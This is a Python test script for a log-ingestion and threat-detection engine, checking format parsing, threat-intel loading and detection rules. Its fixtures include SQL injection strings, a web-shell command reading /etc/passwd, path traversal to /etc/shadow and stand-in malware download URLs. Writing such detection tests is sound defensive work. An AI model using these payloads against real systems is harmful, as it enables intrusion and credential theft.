"""Universal Detection v2 verification (docs/specs/universal_detection_v2.md Waves 1-4).

    python tests/check_universal_detection_v2.py [repo] --scratch DIR

Covers:
  - Wave 1: OCSF/ECS extended columns in raw_events, legacy 16-col DB backward compat,
            Universal Ingest extraction (IIS W3C, Nginx/Proxy JSON, DNS JSON, EDR hash JSON,
            ECS, CEF, LEEF) including extras JSON.
  - Wave 2: Multi-type offline threat intel (IP, domain + subdomain, hash MD5/SHA1/SHA256,
            URL, STIX 2.1, internal-domain rejection) + R3007/R3008/R3009.
  - Wave 3: Sliding time windows on R2000/R2002/R2005/R2006/R2008/R2009/R3001 (chunked exfil)
            + R4001-R4005 positive & benign negative fixtures + metadata/Thai/area checks.
  - Wave 4: Non-Windows SigmaHQ engine (group scoping, zero built-in bleed, SQL dry-run of
            100% bundled generic_rules.json when present in Docker, real Web/CloudTrail/Linux hits).
"""
from __future__ import annotations

import argparse
import json
import os
import sys
import tempfile
from datetime import datetime, timedelta
from pathlib import Path

os.environ.setdefault("TRIAGE_ENABLED", "0")

FAILED: list[str] = []


def check(ok: bool, what: str) -> None:
    print(f"  {'ok  ' if ok else 'FAIL'} {what}")
    if not ok:
        FAILED.append(what)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("repo", nargs="?", default=str(Path(__file__).resolve().parent.parent))
    ap.add_argument("--scratch", default=None)
    args = ap.parse_args()
    sys.path.insert(0, args.repo)

    scratch = Path(args.scratch) if args.scratch else Path(tempfile.mkdtemp(prefix="udv2-"))
    scratch.mkdir(parents=True, exist_ok=True)
    os.environ["DATA_DIR"] = str(scratch / "store")

    import duckdb

    from app.services.case import event_queries
    from app.services.detection import (
        areas,
        intel,
        rule_meta,
        rules,
        rules_sigma,
        rules_sigma_generic,
        sigma,
        sigma_generic,
    )
    from app.services.ingest import custom_profiles, pipeline
    from app.services.report import report_th
    from app.services.store import db, storage

    # ------------------------------------------------------------------ Wave 1
    print("Wave 1: extended schema, legacy 16-col compat & Universal Ingest extraction")

    # 1a. Legacy 16-column DuckDB file stays 100% readable and runnable
    legacy = duckdb.connect()
    legacy.execute("""
        CREATE TABLE raw_events (
          row_id BIGINT, ts TIMESTAMP, ts_raw VARCHAR, srcip VARCHAR, dstip VARCHAR,
          dstport VARCHAR, username VARCHAR, program VARCHAR, hostname VARCHAR,
          action VARCHAR, verdict VARCHAR, app VARCHAR, risk INTEGER,
          bytes_sent BIGINT, category VARCHAR, raw VARCHAR
        );
        CREATE TABLE findings (
          row_id BIGINT, rid VARCHAR, lvl INTEGER, descr VARCHAR, mitre VARCHAR[],
          entity_src VARCHAR, entity_user VARCHAR
        );
        CREATE TABLE escalations (row_id BIGINT, rid VARCHAR, pattern VARCHAR);
    """)
    intel.create_table(legacy)
    legacy.execute(
        "INSERT INTO raw_events VALUES (0, TIMESTAMP '2026-06-01 10:00:00', '2026-06-01 10:00:00', "
        "'203.0.113.5', '10.0.0.1', '22', 'alice', 'sshd', 'srv1', 'auth_failed', NULL, NULL, NULL, NULL, NULL, 'x')"
    )
    check(len(db.raw_columns(legacy)) == 16, f"legacy 16-col table detected ({len(db.raw_columns(legacy))})")
    try:
        intel.fill(legacy)
        rules.apply_rules(legacy)
        check(True, "legacy 16-col DB runs intel.fill() + rules.apply_rules() with 0 Binder errors")
    except Exception as exc:
        check(False, f"legacy 16-col DB raised: {exc}")

    # 1b. IIS W3C -> composite url, http_method, http_status, bytes_recv, domain, user_agent
    company = storage.create_company("UDv2 Co")
    co_id = company["company_id"]
    iis_path = scratch / "iis.log"
    iis_lines = [
        "#Software: Microsoft Internet Information Services 10.0",
        "#Version: 1.0",
        "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs-host sc-status sc-bytes cs-bytes",
    ]
    for i in range(6):
        q = "id=1%27%20OR%201=1" if i == 0 else f"page={i}"
        iis_lines.append(
            f"2026-07-01 10:0{i}:00 10.10.1.5 GET /api/items {q} 443 - 198.51.100.7 Mozilla/5.0 app.corp.example 200 1200 350"
        )
    iis_path.write_text("\n".join(iis_lines) + "\n", encoding="utf-8")
    cid_iis = storage.create_case("iis.log", "log", iis_path.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_iis, iis_path, "log")
    con_iis = db.connect(cid_iis, read_only=True)
    r0 = con_iis.execute(
        "SELECT url, http_method, http_status, bytes_recv, bytes_sent, domain, user_agent, verdict "
        "FROM raw_events ORDER BY row_id LIMIT 1"
    ).fetchone()
    con_iis.close()
    check(r0[0] == "/api/items?id=1%27%20OR%201=1", f"IIS composite url stem+query ({r0[0]})")
    check(r0[1] == "GET" and r0[2] == 200 and r0[3] == 1200 and r0[4] == 350,
          f"IIS method/status/bytes_recv/bytes_sent ({r0[1:5]})")
    check(r0[5] == "app.corp.example" and r0[6] == "Mozilla/5.0" and r0[7] == "allow",
          f"IIS domain/user_agent/verdict ({r0[5:]})")
    ev_list = event_queries.list_raw(cid_iis, 5, 0)
    check(ev_list and ev_list[0].get("url") == "/api/items?id=1%27%20OR%201=1" and ev_list[0].get("http_status") == 200,
          "event_queries.list_raw exposes extended columns cleanly")

    # 1c. ECS JSON + CEF + LEEF extended fields & extras JSON
    ecs_path = scratch / "ecs.jsonl"
    sha_bad = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    md5_bad = "44d88612fea8a8f36de82e1278abb02f"
    ecs_rec = {
        "@timestamp": "2026-07-01T11:00:00Z",
        "source": {"ip": "10.0.5.9", "bytes": 420},
        "destination": {"ip": "1.2.3.4", "port": 443, "bytes": 9800},
        "dns": {"question": {"name": "sub.evil-c2.org"}},
        "url": {"original": "https://evil-drop.org/stage2.bin"},
        "http": {"request": {"method": "POST"}, "response": {"status_code": 200}},
        "user_agent": {"original": "curl/8.0"},
        "file": {"hash": {"sha256": sha_bad}},
        "event": {"action": "allow", "category": "web"},
        "custom_tag": "lab_extra_value",
    }
    ecs_path.write_text(json.dumps(ecs_rec) + "\n", encoding="utf-8")
    cid_ecs = storage.create_case("ecs.jsonl", "json", ecs_path.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_ecs, ecs_path, "json")
    con_ecs = db.connect(cid_ecs, read_only=True)
    re0 = con_ecs.execute(
        "SELECT domain, url, http_method, http_status, user_agent, bytes_recv, file_hash, extras "
        "FROM raw_events LIMIT 1"
    ).fetchone()
    con_ecs.close()
    check(re0[0] == "sub.evil-c2.org" and re0[1] == "https://evil-drop.org/stage2.bin",
          f"ECS domain & url ({re0[0]}, {re0[1]})")
    check(re0[2] == "POST" and re0[3] == 200 and re0[4] == "curl/8.0" and re0[5] == 9800,
          f"ECS http_method/status/ua/bytes_recv ({re0[2:6]})")
    check(re0[6] == sha_bad and re0[7] and "lab_extra_value" in re0[7],
          "ECS file_hash & extras JSON preserved")

    # 1d. Regression checks: CSV SQL fast path extras + whitespace header + domain:port,
    #     UTF-8 _pack_extras, numeric TLD rejection, IIS composite_url with all-dash queries,
    #     and Splunk envelope 24-col preservation.
    from app.services.ingest import infer as _infer, products as _products
    thai_row = {f"k{i}": "ภาษาไทยทดสอบข้อมูลยาวๆ" * 12 for i in range(30)}
    packed_th = custom_profiles._pack_extras(thai_row)
    check(packed_th is not None and len(packed_th.encode("utf-8")) <= custom_profiles.MAX_EXTRAS_BYTES
          and isinstance(json.loads(packed_th), dict),
          "UTF-8 Thai _pack_extras stays valid JSON within MAX_EXTRAS_BYTES (never drops to NULL)")
    big_cloud = {f"blob_{i}": "x" * 400 for i in range(15)}
    big_cloud["eventName"] = "StopLogging"
    big_cloud["errorCode"] = "AccessDeniedException"
    packed_big = json.loads(custom_profiles._pack_extras(big_cloud) or "{}")
    check(packed_big.get("eventName") == "StopLogging" and packed_big.get("errorCode") == "AccessDeniedException",
          f"_pack_extras prioritizes security keys on >4KB records ({list(packed_big)[:4]})")
    check(intel._clean_domain("1.0") is None and intel._clean_domain("2026.01.01") is None
          and custom_profiles._clean_domain("1.0") is None
          and custom_profiles._clean_domain("app.example.com:8443") == "app.example.com"
          and intel._clean_url("https://evil.org./a/b/") == "evil.org/a/b",
          "numeric TLDs rejected; host:port and trailing-dot URL host normalized")
    # C2: load_stage_24 handles escaped quotes inside JSON extras without corrupting JSON (gotcha #39)
    ecs_esc = scratch / "ecs_esc.jsonl"
    ecs_esc.write_text(json.dumps({
        "@timestamp": "2026-07-01T11:30:00Z",
        "host": {"name": "web01"},
        "process": {"name": "cat", "executable": "/usr/bin/cat", "command_line": 'bash -c "cat /etc/shadow"'},
    }) + "\n", encoding="utf-8")
    cid_esc = storage.create_case("ecs_esc.jsonl", "json", ecs_esc.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_esc, ecs_esc, "json")
    con_esc = db.connect(cid_esc, read_only=True)
    esc_prog, esc_ex = con_esc.execute("SELECT program, extras FROM raw_events LIMIT 1").fetchone()
    con_esc.close()
    esc_parsed = json.loads(esc_ex or "{}")
    check(esc_prog == "/usr/bin/cat" and esc_parsed.get("process.name") == "cat"
          and esc_parsed.get("process.command_line") == 'bash -c "cat /etc/shadow"',
          f"ECS keeps process.executable + sibling process.name + escaped-quote JSON extras ({esc_prog}, {esc_parsed})")
    # Python streaming path scrubs _EMPTY_SENTINELS on text fields & falls through coalesce lists
    coal_out: set[str] = set()
    coal_ex = custom_profiles._extract_from_row(
        {"user.name": "-", "source.user.name": "alice", "host.name": "N/A"},
        {"username": ["user.name", "source.user.name"], "hostname": "host.name"},
        consumed_out=coal_out,
    )
    coal_can = custom_profiles._to_canonical({"username": "-", "hostname": "NULL", "app": "n/a", "action": "failed"}, "raw")
    check(coal_ex["username"] == "alice" and coal_out == {"source.user.name"}
          and coal_can["username"] is None and coal_can["hostname"] is None
          and coal_can["app"] is None and coal_can["action"] is None,
          f"Python path scrubs sentinels on text fields & coalesce fallthrough ({coal_ex}, {coal_can['username']}, {coal_can['action']})")
    iis_dash = [
        {"date": "2026-07-01", "time": f"10:0{i}:00", "c-ip": "198.51.100.7",
         "cs-method": "GET", "cs-uri-stem": "/index.html", "cs-uri-query": "-", "sc-status": "200"}
        for i in range(6)
    ]
    inf_dash = _infer.infer_records(iis_dash)
    check(inf_dash.get("composite_url") == ["cs-uri-stem", "cs-uri-query"],
          f"IIS composite_url detected even when sampled cs-uri-query is all '-' ({inf_dash.get('composite_url')})")

    # CSV SQL fast path: CloudTrail-like CSV with unmapped eventName + whitespace header + domain:port + '-' sentinels
    ct_csv = scratch / "cloudtrail_fast.csv"
    ct_csv.write_text(
        "eventTime,sourceIPAddress,userName, domain ,eventName,eventSource\n"
        "2026-07-01T12:00:00Z,203.0.113.70,admin,api.example.org:443,StopLogging,cloudtrail.amazonaws.com\n"
        "2026-07-01T12:01:00Z,-,-,api.example.org:443,DescribeInstances,ec2.amazonaws.com\n"
        "2026-07-01T12:02:00Z,203.0.113.70,admin,api.example.org:443,DescribeInstances,ec2.amazonaws.com\n"
        "2026-07-01T12:03:00Z,203.0.113.70,admin,api.example.org:443,DescribeInstances,ec2.amazonaws.com\n"
        "2026-07-01T12:04:00Z,203.0.113.70,admin,api.example.org:443,DescribeInstances,ec2.amazonaws.com\n",
        encoding="utf-8",
    )
    cid_csv = storage.create_case("cloudtrail_fast.csv", "csv", ct_csv.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_csv, ct_csv, "csv")
    con_csv = db.connect(cid_csv, read_only=True)
    csv_row0 = con_csv.execute("SELECT domain, extras FROM raw_events ORDER BY row_id LIMIT 1").fetchone()
    csv_row1 = con_csv.execute("SELECT srcip, username FROM raw_events ORDER BY row_id LIMIT 1 OFFSET 1").fetchone()
    csv_rids = {r[0] for r in con_csv.execute("SELECT DISTINCT rid FROM findings").fetchall()}
    con_csv.close()
    check(csv_row0[0] == "api.example.org" and csv_row0[1] and "StopLogging" in csv_row0[1]
          and csv_row1 == (None, None) and "R4005" in csv_rids,
          f"CSV SQL fast path preserves extras, strips domain:port, scrubs '-' sentinels, and fires R4005 ({csv_row0}, {csv_row1}, {sorted(csv_rids)})")

    # Splunk CSV envelope wrapping CEF with extended v2 columns (url, domain, file_hash, extras)
    env_csv = scratch / "splunk_cef.csv"
    cef_payload = (
        f"CEF:0|ACME|Proxy|1.0|100|HTTP|5|src=10.0.9.1 dst=1.2.3.4 dpt=443 "
        f"dhost=sub.evil-c2.org request=HTTPS://Evil-Drop.org/Stage2/Payload.BIN "
        f"requestMethod=GET statusCode=200 requestClientApplication=curl/8.0 "
        f"fileHash={sha_bad} customField=env_extra_ok"
    )
    env_csv.write_text(
        '_time,host,sourcetype,_raw\n'
        + "".join(f'2026-07-01T13:0{i}:00Z,proxy01,cef,"{cef_payload}"\n' for i in range(5)),
        encoding="utf-8",
    )
    cid_env = storage.create_case("splunk_cef.csv", "csv", env_csv.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_env, env_csv, "csv")
    con_env = db.connect(cid_env, read_only=True)
    er0 = con_env.execute(
        "SELECT domain, url, http_method, http_status, user_agent, file_hash, extras FROM raw_events LIMIT 1"
    ).fetchone()
    con_env.close()
    check(er0[0] == "sub.evil-c2.org" and er0[1] == "HTTPS://Evil-Drop.org/Stage2/Payload.BIN"
          and er0[2] == "GET" and er0[3] == 200 and er0[4] == "curl/8.0"
          and er0[5] == sha_bad and er0[6] and "env_extra_ok" in er0[6],
          f"envelopes.py preserves all 8 extended v2 columns & extras ({er0})")

    # ------------------------------------------------------------------ Wave 2
    print("Wave 2: multi-type offline threat intel (IP, domain, hash, URL, STIX 2.1) & R3007-R3009")
    idir = intel.intel_dir()
    idir.mkdir(parents=True, exist_ok=True)
    (idir / "01_domains.csv").write_text(
        "# ThreatFox sample\n"
        "# ioc_value,ioc_type,malware_printable\n"
        "evil-c2.org,domain,CobaltStrike\n"
        "dc01.corp.local,domain,ShouldBeRejected\n"
        "internal.lan,domain,ShouldBeRejected\n",
        encoding="utf-8",
    )
    (idir / "02_urls.csv").write_text(
        "url,threat\n"
        "https://evil-drop.org/stage2.bin,Emotet\n"
        "https://Evil-Drop.org/Stage2/Payload.BIN,MixedCaseUrl\n"
        "http://10.0.0.5/private.exe,ShouldBeRejected\n",
        encoding="utf-8",
    )
    (idir / "03_hashes.csv").write_text(
        "sha256_hash,md5_hash,signature\n"
        f"{sha_bad},{md5_bad},EICAR-Test\n"
        "12345678901234567890123456789012,99999999999999999999999999999999,DigitsRejected\n",
        encoding="utf-8",
    )
    (idir / "04_stix.json").write_text(json.dumps({
        "type": "bundle",
        "objects": [
            {"type": "identity", "id": "identity--1", "name": "MISP-Lab"},
            {"type": "indicator", "id": "indicator--1", "name": "BadDom", "pattern_type": "stix",
             "pattern": "[domain-name:value = 'stix-bad.net']"},
            {"type": "indicator", "id": "indicator--2", "name": "BadHash", "pattern_type": "stix",
             "pattern": "[file:hashes.'SHA-256' = 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa']"},
            {"type": "indicator", "id": "indicator--3", "name": "BadUrl", "pattern_type": "stix",
             "pattern": "[url:value = 'https://stix-drop.net/a/b']"},
            {"type": "indicator", "id": "indicator--4", "name": "CompoundSkipped", "pattern_type": "stix",
             "pattern": "[domain-name:value = 'compound.net' AND network-traffic:dst_port = 443]"},
            {"type": "indicator", "id": "indicator--5", "name": "RevokedSkipped", "revoked": True,
             "pattern_type": "stix", "pattern": "[domain-name:value = 'revoked.net']"},
        ],
    }), encoding="utf-8")
    intel.staging_path().unlink(missing_ok=True)
    loaded = intel.load_indicators()
    by_type = {}
    for val, itype, src, _ in loaded:
        by_type.setdefault(itype, set()).add(val)
    check("evil-c2.org" in by_type.get("domain", set()) and "stix-bad.net" in by_type.get("domain", set()),
          f"CSV + STIX domains loaded ({by_type.get('domain')})")
    check("dc01.corp.local" not in by_type.get("domain", set())
          and "compound.net" not in by_type.get("domain", set())
          and "revoked.net" not in by_type.get("domain", set()),
          "internal TLDs, compound AND, and revoked STIX indicators rejected")
    check(sha_bad in by_type.get("hash", set()) and md5_bad in by_type.get("hash", set())
          and "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" in by_type.get("hash", set()),
          "SHA256 + MD5 + STIX hashes loaded (decimal-only rejected)")
    check("evil-drop.org/stage2.bin" in by_type.get("url", set())
          and "evil-drop.org/stage2/payload.bin" in by_type.get("url", set())
          and "stix-drop.net/a/b" in by_type.get("url", set()),
          "URLhaus (incl. mixed-case path) + STIX URLs loaded (private IP URL rejected)")

    # Re-ingest Splunk-wrapped CEF with feeds present -> R3007/R3008/R3009 on mixed-case HTTPS:// URL!
    cid_env_ioc = storage.create_case("splunk_cef_ioc.csv", "csv", env_csv.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_env_ioc, env_csv, "csv")
    con_env_ioc = db.connect(cid_env_ioc, read_only=True)
    env_ioc_rids = {r[0] for r in con_env_ioc.execute("SELECT DISTINCT rid FROM findings").fetchall()}
    con_env_ioc.close()
    check({"R3007", "R3008", "R3009"} <= env_ioc_rids,
          f"R3007/R3008/R3009 fire on mixed-case HTTPS:// URL through envelope ({sorted(env_ioc_rids)})")

    # Re-ingest ECS with feeds present -> R3007 (subdomain!), R3008 (hash!), R3009 (URL!)
    cid_ioc = storage.create_case("ecs_ioc.jsonl", "json", ecs_path.stat().st_size, company_id=co_id)["case_id"]
    pipeline.process_case(cid_ioc, ecs_path, "json")
    con_ioc = db.connect(cid_ioc, read_only=True)
    ioc_rids = {r[0] for r in con_ioc.execute("SELECT DISTINCT rid FROM findings").fetchall()}
    con_ioc.close()
    check({"R3007", "R3008", "R3009"} <= ioc_rids,
          f"R3007 (subdomain), R3008 (hash), R3009 (URL) all fire ({sorted(ioc_rids)})")

    # ------------------------------------------------------------------ Wave 3
    print("Wave 3: sliding time windows & R4001-R4005 cross-vendor behavioral pack")
    con = duckdb.connect()
    con.execute(db.SCHEMA)
    intel.create_table(con)
    con.execute("ALTER TABLE raw_events ADD COLUMN product VARCHAR")
    t0 = datetime(2026, 7, 1, 10, 0, 0)
    rid_seq = 0

    def add_row(**kw):
        nonlocal rid_seq
        cols = ["row_id"] + list(kw.keys())
        vals = [rid_seq] + list(kw.values())
        rid_seq += 1
        con.execute(
            f"INSERT INTO raw_events ({', '.join(cols)}) VALUES ({', '.join('?' for _ in vals)})",
            vals,
        )
        return rid_seq - 1

    # R2000/R2008: 3 fails spread 30 days apart (NO hit) vs 3 fails in 20m + login 10m later (R2000 + R2008)
    # Plus R2008 pre-burst negative, interleaved-burst positive (I1a), and same-second positive/negative (I1b)
    for d in (0, 30, 60):
        add_row(ts=t0 + timedelta(days=d), srcip="198.51.100.1", username="slowtypo", action="auth_failed")
    for m in (0, 10, 20):
        add_row(ts=t0 + timedelta(minutes=m), srcip="198.51.100.2", username="victim", action="auth_failed")
    add_row(ts=t0 + timedelta(minutes=30), srcip="198.51.100.2", username="victim", action="auth_success")
    add_row(ts=t0, srcip="198.51.100.99", username="earlyok", action="auth_failed")
    r2008_early_login = add_row(ts=t0 + timedelta(days=1), srcip="198.51.100.99", username="earlyok", action="auth_success")
    for m in (0, 5, 10):
        add_row(ts=t0 + timedelta(days=90, minutes=m), srcip="198.51.100.99", username="earlyok", action="auth_failed")
    # Interleaved burst: alice fails 10:00..10:02, bob fails 11:10..11:12, alice logs in 11:15 -> MUST catch alice!
    for m in (0, 1, 2):
        add_row(ts=t0 + timedelta(minutes=m), srcip="198.51.100.98", username="alice", action="auth_failed")
    for m in (70, 71, 72):
        add_row(ts=t0 + timedelta(minutes=m), srcip="198.51.100.98", username="bob", action="auth_failed")
    r2008_interleaved = add_row(ts=t0 + timedelta(minutes=75), srcip="198.51.100.98", username="alice", action="auth_success")
    # Same-second: 3 fails then success at same ts (HIT), vs success before 3rd fail at same ts (NO hit)
    for _ in range(3):
        add_row(ts=t0 + timedelta(hours=5), srcip="198.51.100.97", username="fastu", action="auth_failed")
    r2008_samesec_hit = add_row(ts=t0 + timedelta(hours=5), srcip="198.51.100.97", username="fastu", action="auth_success")
    add_row(ts=t0 + timedelta(hours=6), srcip="198.51.100.96", username="earlysec", action="auth_failed")
    r2008_samesec_fp = add_row(ts=t0 + timedelta(hours=6), srcip="198.51.100.96", username="earlysec", action="auth_success")
    add_row(ts=t0 + timedelta(hours=6), srcip="198.51.100.96", username="earlysec", action="auth_failed")
    add_row(ts=t0 + timedelta(hours=6), srcip="198.51.100.96", username="earlysec", action="auth_failed")
    # Same-second different-user edge case: 3x bob fail, alice success, alice fail at same ts -> MUST NOT flag alice!
    for _ in range(3):
        add_row(ts=t0 + timedelta(hours=7), srcip="198.51.100.95", username="bob", action="auth_failed")
    r2008_diffuser_fp = add_row(ts=t0 + timedelta(hours=7), srcip="198.51.100.95", username="alice", action="auth_success")
    add_row(ts=t0 + timedelta(hours=7), srcip="198.51.100.95", username="alice", action="auth_failed")

    # R2002: 10 refused ports spread across 10 days (NO hit) vs 10 in 15m (HIT)
    for i in range(10):
        add_row(ts=t0 + timedelta(days=i), srcip="198.51.100.3", dstport=str(1000 + i), verdict="deny")
    for i in range(10):
        add_row(ts=t0 + timedelta(minutes=i), srcip="198.51.100.4", dstport=str(2000 + i), verdict="deny")

    # R2005: 5 distinct IPs failing over 4 days (Entra KM23 pattern -> HIT)
    for i in range(5):
        add_row(ts=t0 + timedelta(days=i), srcip=f"198.51.100.{20 + i}", username="km23user", action="auth_failed")

    # R2006: 4 distinct IPs succeeding straddling clock hour 10:50..11:10 (HIT!)
    for idx, mins in enumerate((50, 55, 65, 70)):
        add_row(ts=t0 + timedelta(minutes=mins), srcip=f"198.51.100.{30 + idx}", username="pooluser", action="auth_success")

    # R2009: 3 accounts spread 30d (NO hit) vs 3 accounts in 2h (HIT)
    for idx, d in enumerate((0, 30, 60)):
        add_row(ts=t0 + timedelta(days=d), srcip="198.51.100.40", username=f"old{idx}", action="auth_failed")
    for idx, m in enumerate((0, 40, 80)):
        add_row(ts=t0 + timedelta(minutes=m), srcip="198.51.100.41", username=f"sp{idx}", action="auth_failed")

    # R3001: chunked 6 x 10MB in 20m (HIT!)
    for i in range(6):
        add_row(ts=t0 + timedelta(minutes=i * 3), srcip="10.0.1.5", dstip="1.2.3.9", bytes_sent=10_000_000, verdict="allow")

    # R4001: web exploit (SQLi 200 -> high, shell cmd=id -> high, 302 redirect -> medium,
    # traversal 403+deny -> medium, ECS 403 without verdict -> medium, proxy-allowed 404 -> high,
    # benign PayPal ?cmd=_xclick & OWA ?cmd=contents -> NO hit!)
    r4001_sqli = add_row(ts=t0, srcip="203.0.113.10", url="/login?user=admin%27%20OR%201%3d1", http_status=200, verdict="allow")
    r4001_cmd = add_row(ts=t0, srcip="203.0.113.10", url="/shell.php?cmd=cat%20/etc/passwd", http_status=200, verdict="allow")
    r4001_redir = add_row(ts=t0, srcip="203.0.113.10", url="/.env", http_status=302, verdict="allow")
    r4001_trav = add_row(ts=t0, srcip="203.0.113.10", url="/files/../../etc/passwd", http_status=403, verdict="deny")
    r4001_ecs403 = add_row(ts=t0, srcip="203.0.113.10", url="/files/../../etc/shadow", http_status=403)
    r4001_allow404 = add_row(ts=t0, srcip="203.0.113.10", url="/.git/config", http_status=404, verdict="allow")
    r4001_env = add_row(ts=t0, srcip="203.0.113.10", url="/.env", http_status=200, verdict="allow")
    r4001_ok = add_row(ts=t0, srcip="203.0.113.11", url="/api/v1/orders?page=2&sort=asc", http_status=200, verdict="allow")
    r4001_paypal = add_row(ts=t0, srcip="203.0.113.11", url="/cgi-bin/webscr?cmd=_xclick&item=1", http_status=200, verdict="allow")
    r4001_owa = add_row(ts=t0, srcip="203.0.113.11", url="/owa/?cmd=contents&module=inbox", http_status=200, verdict="allow")

    # R4002: 4 x 401 on /admin then 200 on /admin in 10m (HIT) vs cross-path /favicon.ico 200 (NO hit)
    # vs 2 x 401 then 200 (NO hit) vs future/same-second causal-inversion negatives (NO hit)
    for m in (0, 2, 4, 6):
        add_row(ts=t0 + timedelta(minutes=m), srcip="203.0.113.20", url="/admin", http_status=401, verdict="deny")
    r4002_hit = add_row(ts=t0 + timedelta(minutes=8), srcip="203.0.113.20", url="/admin", http_status=200, verdict="allow")
    r4002_favicon = add_row(ts=t0 + timedelta(minutes=9), srcip="203.0.113.20", url="/favicon.ico", http_status=200, verdict="allow")
    r4002_otherpath = add_row(ts=t0 + timedelta(minutes=9), srcip="203.0.113.20", url="/public/health", http_status=200, verdict="allow")
    for m in (0, 2):
        add_row(ts=t0 + timedelta(minutes=m), srcip="203.0.113.21", url="/admin", http_status=401, verdict="deny")
    add_row(ts=t0 + timedelta(minutes=4), srcip="203.0.113.21", url="/admin", http_status=200, verdict="allow")
    add_row(ts=t0, srcip="203.0.113.22", url="/admin", http_status=401, verdict="deny")
    r4002_causal_fp = add_row(ts=t0 + timedelta(minutes=1), srcip="203.0.113.22", url="/admin", http_status=200, verdict="allow")
    add_row(ts=t0 + timedelta(minutes=30), srcip="203.0.113.22", url="/admin", http_status=401, verdict="deny")
    add_row(ts=t0 + timedelta(minutes=40), srcip="203.0.113.22", url="/admin", http_status=401, verdict="deny")
    r4002_samesec_fp = add_row(ts=t0 + timedelta(hours=3), srcip="203.0.113.23", url="/index.html", http_status=200, verdict="allow")
    for _ in range(3):
        add_row(ts=t0 + timedelta(hours=3), srcip="203.0.113.23", url="/api/me", http_status=401, verdict="deny")

    # R4003: 22 distinct 404 paths in 10m (with app=url too -> must NOT double-fire R2003!) + 1 benign 200 vs 22 over 22 days
    for i in range(22):
        add_row(ts=t0 + timedelta(seconds=i * 20), srcip="203.0.113.30", url=f"/probe-{i}", app=f"/probe-{i}", http_status=404, verdict="deny")
    r4003_ok200 = add_row(ts=t0 + timedelta(minutes=1), srcip="203.0.113.30", url="/index.html", http_status=200, verdict="allow")
    for i in range(22):
        add_row(ts=t0 + timedelta(days=i), srcip="203.0.113.31", url=f"/slow-{i}", http_status=404, verdict="deny")

    # R4004: single-label tunneling (32 in 10m -> high) + multi-label tunneling (32 in 10m -> high)
    # + isolated 50-char label (-> medium) vs benign CDN/AV/SaaS/DKIM/arpa/internal/2-label/.co.th/.co.id
    for i in range(32):
        add_row(ts=t0 + timedelta(seconds=i * 10), srcip="10.0.2.8", domain=f"a1b2c3d4e5f6g7h8i9j0{i:04d}.c2tunnel.org")
    r4004_multi_rows = set()
    for i in range(32):
        r4004_multi_rows.add(add_row(
            ts=t0 + timedelta(seconds=i * 10), srcip="10.0.2.18",
            domain=f"a1b2c3d4.e5f6g7h8.i9j0{i:04d}.multitun.org",
        ))
    r4004_long = add_row(ts=t0, srcip="10.0.2.9", domain="a9b8c7d6e5f4g3h2j1k0m9n8p7q6r5s4t3u2v1w0x9y8z7.exfil.io")
    r4004_cdn = add_row(ts=t0, srcip="10.0.2.10", domain="a9b8c7d6e5f4g3h2j1k0m9n8p7q6r5s4t3u2v1w0x9y8z7.cloudfront.net")
    r4004_av = add_row(ts=t0, srcip="10.0.2.10", domain="a9b8c7d6e5f4g3h2j1k0m9n8p7q6r5s4t3u2v1w0x9y8z7.sophosxl.net")
    r4004_saas = add_row(ts=t0, srcip="10.0.2.10", domain="a9b8c7d6e5f4g3h2j1k0m9n8p7q6r5s4t3u2v1w0x9y8z7.office365.com")
    r4004_arpa = add_row(ts=t0, srcip="10.0.2.10", domain="10.2.0.10.in-addr.arpa")
    r4004_dkim = add_row(ts=t0, srcip="10.0.2.10", domain="selector1._domainkey.company.com")
    r4004_2lbl = add_row(ts=t0, srcip="10.0.2.11", domain="a9b8c7d6e5f4g3h2j1k0m9n8p7q6r5s4t3u2v1w0x9y8z7.com")
    r4004_internal = add_row(ts=t0, srcip="10.0.2.11", domain="prod-ap-southeast-1-payment-gateway-v2-blue-01.corp.local")
    r4004_coth_rows = set()
    for i in range(32):
        r4004_coth_rows.add(add_row(
            ts=t0 + timedelta(seconds=i * 10), srcip="10.0.2.12",
            domain=f"enterprise-corp-thailand-{i:04d}.co.th",
        ))
        r4004_coth_rows.add(add_row(
            ts=t0 + timedelta(seconds=i * 10), srcip="10.0.2.13",
            domain=f"enterprise-corp-indonesia-{i:04d}.co.id",
        ))

    # R4005: AWS/Okta/Azure/GCP (high vs dual-use medium vs Azure/GCP/Okta denied medium) + malformed extras + benign
    r4005_stop = add_row(ts=t0, srcip="203.0.113.50", username="attacker", extras=json.dumps({"eventName": "StopLogging", "eventSource": "cloudtrail.amazonaws.com"}))
    r4005_key = add_row(ts=t0, srcip="203.0.113.50", username="attacker", extras=json.dumps({"eventName": "CreateAccessKey", "eventSource": "iam.amazonaws.com"}))
    r4005_gd = add_row(ts=t0, srcip="203.0.113.50", username="attacker", extras=json.dumps({"eventName": "DeleteDetector", "eventSource": "guardduty.amazonaws.com"}))
    r4005_okta = add_row(ts=t0, srcip="203.0.113.51", username="admin", extras=json.dumps({"eventType": "user.mfa.factor.deactivate", "actor.alternateId": "admin@co.com"}))
    r4005_okta_fail = add_row(ts=t0, srcip="203.0.113.51", username="admin", extras=json.dumps({"eventType": "user.mfa.factor.deactivate", "outcome.result": "FAILURE"}))
    r4005_deny = add_row(ts=t0, srcip="203.0.113.52", username="bob", verdict="deny", extras=json.dumps({"eventName": "DeleteTrail"}))
    r4005_err = add_row(ts=t0, srcip="203.0.113.52", username="bob", extras=json.dumps({"eventName": "DeleteTrail", "errorCode": "AccessDeniedException"}))
    r4005_az = add_row(ts=t0, srcip="203.0.113.54", username="azadmin", extras=json.dumps({"operationName.value": "Microsoft.Insights/activityLogAlerts/delete"}))
